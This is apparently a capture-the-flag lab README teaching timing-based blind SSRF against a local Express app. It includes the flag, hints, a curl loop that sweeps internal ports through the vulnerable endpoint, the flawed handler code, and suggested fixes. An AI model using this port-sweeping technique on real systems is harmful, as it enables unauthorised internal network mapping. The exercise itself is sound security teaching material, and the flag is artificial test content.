# Blind SSRF — Medium

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Medium — identical response body, measurable timing

## Real-World Context

This is the exact same logical structure as timing-based blind SQL
injection — just applied to SSRF. Removing information from the
*content* of a response doesn't remove information carried by *when*
the response arrives. Any feature that waits on a server-side action
before replying — no matter how little it tells you in the body — can
leak a timing side-channel, and attackers routinely use this to map
internal networks blind.

## Objective

StatusPinger's response is now completely identical no matter what
happens — always `{"status":"checked"}`. Find the internal admin
service anyway, using nothing but response timing. There's also a
decoy internal service nearby that responds instantly, specifically so
you can confirm the delay you're measuring is real signal, not just
"anything open is slow."

Flag: `FLAG{blind_ssrf_timing_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12202
```

Visit: `http://localhost:12202`

## Tools to Use

- **Burp Suite** (Repeater, with response time shown; or Intruder with
  a column for response time across a sweep) — ideal for this
- **curl** — `-w "%{time_total}"` gives you the exact number directly

## Hints

1. Confirm the response body really is identical for a closed port, a
   normal open port, and whatever you're looking for — there's nothing
   to read there anymore.
2. Time each request instead. A closed port fails near-instantly. An
   ordinary open port (try `19012`) responds fast too.
3. Sweep a small range around port `19000`–`19010` and look for the one
   response that's dramatically slower than all the others.

## Curl Hints

```bash
for p in $(seq 19000 19010); do
  t=$(curl -s -o /dev/null -w "%{time_total}" -X POST http://localhost:12202/ping-service -d "host=localhost&port=$p")
  echo "port $p -> ${t}s"
done

curl -s http://localhost:12202/check-solve
```

## What's Actually Happening (read after solving)

```js
const probe = http.get({ host, port: p, path: '/' }, (pres) => {
  pres.on('end', () => {
    res.json({ status: 'checked' });   // 🚨 identical every time — but only sent after the probe finishes
  });
});
```

The internal admin service deliberately takes 1.5 seconds to respond
(representing realistic internal auth/logging work). Since this
handler can't reply to you until the probe itself resolves, that delay
is fully visible from the outside — the response *content* was
sanitized, but the response *timing* wasn't, and timing is just as much
a side channel as data. Real fixes: enforce a response time that's
genuinely constant regardless of outcome (surprisingly hard to get
right), or — far more robust — don't let this feature reach arbitrary
internal targets in the first place.
